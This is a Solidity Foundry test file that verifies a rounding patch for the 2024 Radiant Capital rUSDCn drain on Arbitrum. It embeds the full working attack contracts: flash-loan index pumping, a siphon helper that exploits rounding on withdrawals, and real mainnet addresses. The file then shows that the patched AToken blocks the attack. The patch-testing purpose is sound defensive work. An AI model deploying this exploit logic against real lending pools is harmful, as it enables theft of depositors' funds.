// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";
import "./../interface.sol";

// Patch verification for the Radiant Capital rUSDCn drain (Arbitrum, 2024-01-02).
//
// The bug is in Radiant's AToken implementation 0xc0249d74... (shared by rUSDCn and
// rWETH), which converts underlying amounts to scaled shares with WadRayMath.rayDiv,
// rounding HALF UP in both directions:
//
//     mint: amountScaled = amount.rayDiv(index)   // 1.000...01 index -> 1 share
//     burn: amountScaled = amount.rayDiv(index)   // 1.4999...  index -> 1 share burned
//
// Once the attacker has pumped the empty market's liquidityIndex to ~2.718e38
// (one share ~= 271,800 USDC), a withdrawal of 1.5 shares' worth burns only one share.
// The patch (patch/src/contracts/lending/tokenization/AToken.sol + WadRayMath.sol) rounds
// in favour of the pool: mint rounds the shares DOWN, burn rounds them UP (capped at the
// user's own shares so a full withdrawal still burns exactly what the user holds).
//
// The AToken implementation is not in the Playground bundle's source views (it reaches the
// replay only as a code override), so this patch is forge-only. Its patched runtime,
// patch/runtime/0xc0249d74....hex, was compiled from the verified Arbiscan source with
// the settings that reproduce the deployed bytecode exactly (solc 0.8.12, 1000 runs).
//
// anvil_state.json is sparse: the original test/RadiantCapital_exp.sol reverts against it
// (missing aToken/debt-token/oracle/Uniswap state). setUp() therefore loads the same state
// fix-ups the EVM Playground uses (patch/playground-state.json: the site bundle's code
// overrides and storage writes, generated from public/poc-data/2024-01-RadiantCapital.json).
//
// Run: _shared/run_poc.sh 2024-01-RadiantCapital_exp --match-path test/RadiantCapital_patch.sol -vv

interface IRadiantPool {
    function deposit(address asset, uint256 amount, address onBehalfOf, uint16 referralCode) external;
    function withdraw(address asset, uint256 amount, address to) external returns (uint256);
    function borrow(
        address asset,
        uint256 amount,
        uint256 interestRateMode,
        uint16 referralCode,
        address onBehalfOf
    ) external;
    function getReserveNormalizedIncome(address asset) external view returns (uint256);
}

interface IScaled {
    function scaledBalanceOf(address user) external view returns (uint256);
}

address constant AAVE_V3_POOL = 0x794a61358D6845594F94dc1DB02A252b5b4814aD;
address constant RADIANT_POOL = 0xF4B1486DD74D07706052A33d31d7c0AAFD0659E1;
address constant USDC_ADDR = 0xaf88d065e77c8cC2239327C5EDb3A432268e5831;
address constant RUSDCN = 0x3a2d44e354f2d88EF6DA7A5A4646fd70182A7F55;
address constant RWETH = 0x0dF5dfd95966753f01cb80E76dc20EA958238C46;
address constant WETH_ADDR = 0x82aF49447D8a07e3bd95BD0d56f35241523fBab1;
address constant WETH_USDC_POOL = 0xC6962004f452bE9203591991D15f6b388e09E8D0;
address constant ATOKEN_IMPL = 0xc0249d743a17ed44b4F9Ee611B51D26AB2E26444;

/// The attack from test/RadiantCapital_exp.sol (ContractTest.testExploit), moved into its own
/// contract so it can run against both versions. Unchanged apart from `run()` as the entry point.
contract RadiantAttacker {
    IAaveFlashloan private constant AaveV3Pool = IAaveFlashloan(AAVE_V3_POOL);
    IRadiantPool private constant RadiantLendingPool = IRadiantPool(RADIANT_POOL);
    IERC20 private constant USDC = IERC20(USDC_ADDR);
    IERC20 private constant rUSDCn = IERC20(RUSDCN);
    IERC20 private constant WETH = IERC20(WETH_ADDR);
    Uni_Pair_V3 private constant WETH_USDC = Uni_Pair_V3(WETH_USDC_POOL);
    uint160 private constant MAX_SQRT_RATIO = 1_461_446_703_485_210_103_287_273_052_203_988_822_378_723_970_342;
    uint160 private constant MIN_SQRT_RATIO = 4_295_128_739;
    uint8 private operationId;

    function run() external {
        operationId = 1;
        bytes memory params =
            abi.encode(RADIANT_POOL, RUSDCN, RWETH, WETH_USDC_POOL, uint256(1), uint256(0));
        // Start flashloan attack to manipulate the liquidityIndex value
        takeFlashLoan(AAVE_V3_POOL, 3_000_000 * 1e6, params);
    }

    function executeOperation(
        address[] calldata,
        uint256[] calldata,
        uint256[] calldata,
        address,
        bytes calldata
    ) external returns (bool) {
        if ((operationId - 1) != 0) {
            if (operationId == 2) {
                operationId = 3;
                uint256 rUSDCnBalanceBeforeTransfer = rUSDCn.balanceOf(address(this));
                USDC.transfer(address(rUSDCn), rUSDCn.balanceOf(address(this)));
                RadiantLendingPool.withdraw(address(USDC), rUSDCnBalanceBeforeTransfer - 1, address(this));
            }
        } else {
            USDC.approve(address(RadiantLendingPool), type(uint256).max);
            RadiantLendingPool.deposit(address(USDC), 2_000_000 * 1e6, address(this), 0);
            operationId = 2;
            uint8 i;
            while (i < 151) {
                takeFlashLoan(RADIANT_POOL, 2_000_000 * 1e6, abi.encode(type(uint256).max));
                ++i;
            }
            uint256 amountToBorrow = 90_690_695_360_221_284_999;
            RadiantLendingPool.borrow(address(WETH), amountToBorrow, 2, 0, address(this));
            uint256 transferAmount = rUSDCn.balanceOf(address(this));
            RadiantSiphonHelper helper = new RadiantSiphonHelper();
            USDC.approve(address(helper), type(uint256).max);
            helper.siphonFundsFromPool(transferAmount);

            WETH.approve(address(WETH_USDC), type(uint256).max);
            USDC.approve(address(WETH_USDC), type(uint256).max);
            WETH_USDC.swap(address(this), true, 2e18, MIN_SQRT_RATIO + 1, "");
            WETH_USDC.swap(address(this), false, 3_232_558_736, MAX_SQRT_RATIO - 1, "");
        }
        USDC.approve(address(AaveV3Pool), type(uint256).max);
        return true;
    }

    function uniswapV3SwapCallback(int256 amount0Delta, int256 amount1Delta, bytes calldata) external {
        if (amount0Delta > 0) {
            WETH.transfer(address(WETH_USDC), uint256(amount0Delta));
        } else {
            USDC.transfer(address(WETH_USDC), uint256(amount1Delta));
        }
    }

    receive() external payable {}

    function takeFlashLoan(address where, uint256 amount, bytes memory params) internal {
        address[] memory assets = new address[](1);
        assets[0] = address(USDC);
        uint256[] memory amounts = new uint256[](1);
        amounts[0] = amount;
        uint256[] memory interestRateModes = new uint256[](1);
        interestRateModes[0] = 0;
        IAaveFlashloan(where).flashLoan(address(this), assets, amounts, interestRateModes, address(this), params, 0);
    }
}

/// HelperExploit from test/RadiantCapital_exp.sol, unchanged.
contract RadiantSiphonHelper {
    IRadiantPool private constant RadiantLendingPool = IRadiantPool(RADIANT_POOL);
    IERC20 private constant USDC = IERC20(USDC_ADDR);
    IERC20 private constant rUSDCn = IERC20(RUSDCN);

    function siphonFundsFromPool(uint256 amount) external {
        USDC.transferFrom(msg.sender, address(this), amount << 1);
        USDC.approve(address(RadiantLendingPool), type(uint256).max);
        bool depositSingleAmount;
        while (true) {
            if (USDC.balanceOf(address(rUSDCn)) < 1) {
                break;
            }
            if (depositSingleAmount == true) {
                RadiantLendingPool.deposit(address(USDC), amount, address(this), 0);
            } else {
                RadiantLendingPool.deposit(address(USDC), amount << 1, address(this), 0);
                depositSingleAmount = true;
            }
            if (USDC.balanceOf(address(rUSDCn)) > ((amount * 3) >> 1) - 1) {
                RadiantLendingPool.withdraw(address(USDC), ((amount * 3) >> 1) - 1, address(this));
            } else {
                RadiantLendingPool.withdraw(address(USDC), USDC.balanceOf(address(rUSDCn)), address(this));
                USDC.transfer(msg.sender, USDC.balanceOf(address(this)));
            }
        }
    }
}

contract RadiantCapitalPatchTest is Test {
    string constant PATCHED_RUNTIME = "patch/runtime/0xc0249d743a17ed44b4f9ee611b51d26ab2e26444.hex";
    string constant PLAYGROUND_STATE = "patch/playground-state.json";

    IERC20 constant USDC = IERC20(USDC_ADDR);
    IERC20 constant WETH = IERC20(WETH_ADDR);
    IRadiantPool constant POOL = IRadiantPool(RADIANT_POOL);

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8547", 166_405_686);
        _loadPlaygroundState();
        vm.label(AAVE_V3_POOL, "AaveV3Pool");
        vm.label(RADIANT_POOL, "RadiantLendingPool");
        vm.label(USDC_ADDR, "USDC");
        vm.label(RUSDCN, "rUSDCn");
        vm.label(RWETH, "rWETH");
        vm.label(WETH_ADDR, "WETH");
        vm.label(WETH_USDC_POOL, "WETH_USDC");
        vm.label(ATOKEN_IMPL, "AToken implementation");
    }

    /// The Playground's state fix-ups for the sparse fork dump (code overrides + storage writes).
    function _loadPlaygroundState() internal {
        string memory json = vm.readFile(PLAYGROUND_STATE);
        vm.roll(vm.parseJsonUint(json, ".block"));
        vm.warp(vm.parseJsonUint(json, ".timestamp"));
        address[] memory codeAddrs = vm.parseJsonAddressArray(json, ".codeAddrs");
        bytes[] memory codes = vm.parseJsonBytesArray(json, ".codes");
        for (uint256 i; i < codeAddrs.length; ++i) {
            vm.etch(codeAddrs[i], codes[i]);
        }
        address[] memory slotAddrs = vm.parseJsonAddressArray(json, ".slotAddrs");
        bytes32[] memory slots = vm.parseJsonBytes32Array(json, ".slots");
        bytes32[] memory values = vm.parseJsonBytes32Array(json, ".values");
        for (uint256 i; i < slotAddrs.length; ++i) {
            vm.store(slotAddrs[i], slots[i], values[i]);
        }
    }

    function _applyPatch() internal {
        vm.etch(ATOKEN_IMPL, vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// Control: on the original AToken the attack drains rUSDCn's USDC and walks off with WETH.
    function test_vulnerable_drainsReserveAndBorrowsWeth() public {
        RadiantAttacker attacker = new RadiantAttacker();
        uint256 rWethBefore = WETH.balanceOf(RWETH);
        attacker.run();
        uint256 profit = WETH.balanceOf(address(attacker));
        emit log_named_decimal_uint("attacker WETH profit", profit, 18);
        emit log_named_decimal_uint("rUSDCn USDC left", USDC.balanceOf(RUSDCN), 6);
        emit log_named_decimal_uint("rWETH WETH lent out", rWethBefore - WETH.balanceOf(RWETH), 18);
        assertEq(profit, 90_055_430_124_388_189_263, "historical profit");
        assertEq(USDC.balanceOf(RUSDCN), 0, "rUSDCn reserve drained");
    }

    /// Same attack, patched AToken: the siphon's first under-burning withdrawal now burns
    /// two shares instead of one, the next withdrawal exceeds the helper's balance and the
    /// whole transaction reverts — no WETH leaves the pool.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        RadiantAttacker attacker = new RadiantAttacker();
        uint256 rWethBefore = WETH.balanceOf(RWETH);
        uint256 rUsdcBefore = USDC.balanceOf(RUSDCN);
        uint256 aaveUsdcBefore = USDC.balanceOf(0x724dc807b04555b71ed48a6896b6F41593b8C637);

        // Errors.VL_NOT_ENOUGH_AVAILABLE_USER_BALANCE
        vm.expectRevert(bytes("5"));
        attacker.run();

        assertEq(WETH.balanceOf(address(attacker)), 0, "no WETH profit");
        assertEq(WETH.balanceOf(RWETH), rWethBefore, "rWETH liquidity untouched");
        assertEq(USDC.balanceOf(RUSDCN), rUsdcBefore, "rUSDCn USDC untouched");
        assertEq(USDC.balanceOf(0x724dc807b04555b71ed48a6896b6F41593b8C637), aaveUsdcBefore, "Aave USDC untouched");
        emit log_named_decimal_uint("rWETH WETH kept", WETH.balanceOf(RWETH), 18);
    }

    /// The siphon step in isolation, after the same index pump: on the patched AToken a
    /// deposit + 1.5x withdrawal is refused, and a deposit/withdraw round trip at the
    /// inflated index never returns more USDC than was put in.
    function test_patched_roundTripAtInflatedIndexIsNotProfitable() public {
        _applyPatch();
        address user = makeAddr("user");
        // pump the index exactly as the attack does: one depositor holding 1 share, 151 premiums
        _pumpIndex();
        uint256 index = POOL.getReserveNormalizedIncome(USDC_ADDR);
        emit log_named_uint("liquidityIndex after pump", index);
        assertGt(index, 1e38, "index inflated");

        uint256 oneShare = index / 1e27 + 1; // 271,800,000,001 in the attack
        deal(USDC_ADDR, user, 10 * oneShare);
        vm.startPrank(user);
        USDC.approve(RADIANT_POOL, type(uint256).max);
        POOL.deposit(USDC_ADDR, 2 * oneShare, user, 0);
        assertEq(IScaled(RUSDCN).scaledBalanceOf(user), 2, "2 shares for 2 shares' worth");
        POOL.withdraw(USDC_ADDR, (oneShare * 3) / 2 - 1, user); // 1.5 shares' worth
        assertEq(IScaled(RUSDCN).scaledBalanceOf(user), 0, "1.5 shares' worth burns 2 shares (rounded up)");
        POOL.deposit(USDC_ADDR, oneShare, user, 0);
        assertEq(IScaled(RUSDCN).scaledBalanceOf(user), 1, "1 share for 1 share's worth");
        vm.expectRevert(bytes("5")); // VL_NOT_ENOUGH_AVAILABLE_USER_BALANCE
        POOL.withdraw(USDC_ADDR, (oneShare * 3) / 2 - 1, user);
        vm.stopPrank();
        uint256 paidIn = 3 * oneShare;
        uint256 takenOut = (oneShare * 3) / 2 - 1;
        emit log_named_uint("USDC paid in (2 deposits)", paidIn);
        emit log_named_uint("USDC taken out", takenOut);
        assertEq(USDC.balanceOf(user), 10 * oneShare - paidIn + takenOut, "user is down, the pool is not");
    }

    /// Honest users: deposit, partial withdraw and full withdraw (type(uint256).max) still work
    /// on the patched AToken, on both the fresh USDC reserve and the interest-bearing WETH reserve.
    function test_patched_depositAndWithdrawStillWork() public {
        _applyPatch();
        address user = makeAddr("honest");

        deal(USDC_ADDR, user, 1_000e6);
        vm.startPrank(user);
        USDC.approve(RADIANT_POOL, type(uint256).max);
        POOL.deposit(USDC_ADDR, 1_000e6, user, 0);
        assertEq(IERC20(RUSDCN).balanceOf(user), 1_000e6, "rUSDCn minted 1:1");
        POOL.withdraw(USDC_ADDR, 400e6, user);
        assertEq(IERC20(RUSDCN).balanceOf(user), 600e6, "partial withdraw");
        POOL.withdraw(USDC_ADDR, type(uint256).max, user);
        assertEq(IERC20(RUSDCN).balanceOf(user), 0, "full withdraw");
        assertEq(USDC.balanceOf(user), 1_000e6, "all USDC back");
        vm.stopPrank();

        // WETH reserve: liquidityIndex ~1.011e27, so amounts do not divide evenly into shares
        deal(WETH_ADDR, user, 7.123456789012345678 ether);
        vm.startPrank(user);
        WETH.approve(RADIANT_POOL, type(uint256).max);
        POOL.deposit(WETH_ADDR, 7.123456789012345678 ether, user, 0);
        uint256 bal = IERC20(RWETH).balanceOf(user);
        emit log_named_decimal_uint("rWETH balance after deposit", bal, 18);
        assertApproxEqAbs(bal, 7.123456789012345678 ether, 1, "deposit credited (rounded down, <= 1 wei)");
        assertLe(bal, 7.123456789012345678 ether, "never credits more than deposited");
        POOL.withdraw(WETH_ADDR, 1 ether, user);
        POOL.withdraw(WETH_ADDR, type(uint256).max, user);
        vm.stopPrank();
        assertEq(IScaled(RWETH).scaledBalanceOf(user), 0, "all shares burned");
        emit log_named_decimal_uint("WETH back", WETH.balanceOf(user), 18);
        assertApproxEqAbs(WETH.balanceOf(user), 7.123456789012345678 ether, 1, "deposit returned (to the wei)");
    }

    /// Reproduces the attack's index pump with plain pool calls: deposit 2,000,000 USDC,
    /// leave one share, then 151 flash loans whose premiums all accrue to that share.
    function _pumpIndex() internal {
        IndexPumper pumper = new IndexPumper();
        deal(USDC_ADDR, address(pumper), 3_000_000e6);
        pumper.pump();
    }
}

contract IndexPumper {
    IRadiantPool private constant POOL = IRadiantPool(RADIANT_POOL);
    IERC20 private constant USDC = IERC20(USDC_ADDR);
    IERC20 private constant rUSDCn = IERC20(RUSDCN);
    bool private first;

    function pump() external {
        USDC.approve(RADIANT_POOL, type(uint256).max);
        POOL.deposit(USDC_ADDR, 2_000_000e6, address(this), 0);
        first = true;
        for (uint256 i; i < 151; ++i) {
            address[] memory assets = new address[](1);
            assets[0] = USDC_ADDR;
            uint256[] memory amounts = new uint256[](1);
            amounts[0] = 2_000_000e6;
            uint256[] memory modes = new uint256[](1);
            IAaveFlashloan(RADIANT_POOL).flashLoan(address(this), assets, amounts, modes, address(this), "", 0);
        }
    }

    function executeOperation(address[] calldata, uint256[] calldata, uint256[] calldata, address, bytes calldata)
        external
        returns (bool)
    {
        if (first) {
            first = false;
            uint256 bal = rUSDCn.balanceOf(address(this));
            USDC.transfer(RUSDCN, bal);
            POOL.withdraw(USDC_ADDR, bal - 1, address(this));
        }
        return true;
    }
}
